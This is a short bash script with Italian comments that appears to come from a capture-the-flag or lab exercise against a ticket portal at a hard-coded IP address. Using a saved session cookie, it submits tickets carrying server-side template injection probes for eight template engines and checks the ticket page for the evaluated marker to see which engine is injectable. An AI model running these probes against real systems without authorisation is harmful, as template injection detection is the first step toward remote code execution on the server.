#!/bin/bash
# Mostra la pagina di dettaglio di un ticket e testa SSTI per singolo motore.
# Uso: ./20_ticket_detail.sh [ticket_id]     (default: mostra l'ultimo creato)
B="${B:-http://154.57.164.78:39263}"
C="cookies.txt"
[[ -f "$C" ]] || { echo "[-] cookies.txt mancante"; exit 1; }

submit_ticket(){ # $1 = subject payload ; stampa l'id del nuovo ticket
  local loc
  loc=$(curl -s -D - -o /dev/null -b "$C" "$B/tickets" \
    --data-urlencode "subject=$1" \
    --data-urlencode "message=probe" \
    --data-urlencode "issueType=Outage" \
    --data-urlencode "affectedService=Home fiber" \
    --data-urlencode "priority=Normal" \
    --data-urlencode "routerModel=x" \
    --data-urlencode "serviceAddress=x" \
    --data-urlencode "contactMethod=Portal reply" \
    | grep -i '^location:' | tr -d '\r' | awk '{print $2}')
  echo "$loc"
}

if [[ -n "$1" ]]; then
  echo "### Dettaglio /tickets/$1 ###"
  curl -s -b "$C" "$B/tickets/$1"
  exit 0
fi

echo "### Test SSTI per singolo motore sulla pagina di dettaglio ###"
declare -A P=(
  [handlebars]='{{7*7}}'
  [jinja_twig]='{{7*7}}'
  [ejs]='<%= 7*7 %>'
  [pug_jade]='#{7*7}'
  [template_literal]='${7*7}'
  [nunjucks]='{{7*7}}'
  [dot]='{{=7*7}}'
  [handlebars_helper]='{{#with 7}}{{this}}{{/with}}'
)
for eng in "${!P[@]}"; do
  payload="SSTIMARK${P[$eng]}ENDMARK"
  id=$(submit_ticket "$payload")
  [[ -z "$id" ]] && { echo "[$eng] nessun redirect/id"; continue; }
  out=$(curl -s -b "$C" "$B$id" | grep -oE 'SSTIMARK.*ENDMARK' | head -1)
  echo "[$eng] id=$id  payload=${P[$eng]}  ->  ${out:-<non riflesso>}"
done
echo
echo "[i] Se un motore mostra 'SSTIMARK49ENDMARK' -> SSTI con quel motore."
echo "    Per vedere una pagina intera: ./20_ticket_detail.sh <id>"
